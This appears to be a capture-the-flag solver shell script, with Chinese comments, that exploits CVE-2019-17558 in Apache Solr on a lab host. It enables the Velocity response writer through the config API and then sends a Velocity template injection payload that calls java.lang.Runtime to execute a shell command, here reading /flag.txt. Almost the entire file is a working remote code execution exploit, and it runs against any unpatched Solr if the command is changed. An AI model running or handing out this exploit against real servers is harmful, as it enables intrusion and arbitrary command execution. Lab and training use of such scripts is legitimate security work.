#!/bin/sh
# solr01 — CVE-2019-17558，在 dev01 内执行
set -eu

echo "[*] solr01: 注册 Velocity ResponseWriter 并执行模板"
curl -sS -X POST 'http://10.92.20.11:8983/solr/demo/config' \
  -H 'Content-Type: application/json' \
  -d '{"update-queryresponsewriter":{"startup":"lazy","name":"velocity","class":"solr.VelocityResponseWriter","template.base.dir":"","solr.resource.loader.enabled":"true","params.resource.loader.enabled":"true"}}' >/dev/null

out=$(python3 - <<'PY'
import urllib.parse, urllib.request
payload = """#set($x='')
#set($rt=$x.class.forName('java.lang.Runtime'))
#set($chr=$x.class.forName('java.lang.Character'))
#set($str=$x.class.forName('java.lang.String'))
#set($ex=$rt.getRuntime().exec('cat /flag.txt'))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end"""
q = urllib.parse.urlencode({"q": "1", "wt": "velocity", "v.template": "custom", "v.template.custom": payload})
print(urllib.request.urlopen("http://10.92.20.11:8983/solr/demo/select?" + q, timeout=15).read().decode())
PY
)
printf '%s\n' "$out"
case "$out" in
  *'FLAG{solr01'*) echo "[+] solr01 Flag 已获取"; exit 0 ;;
  *) echo "[-] solr01 未获取 Flag"; exit 1 ;;
esac
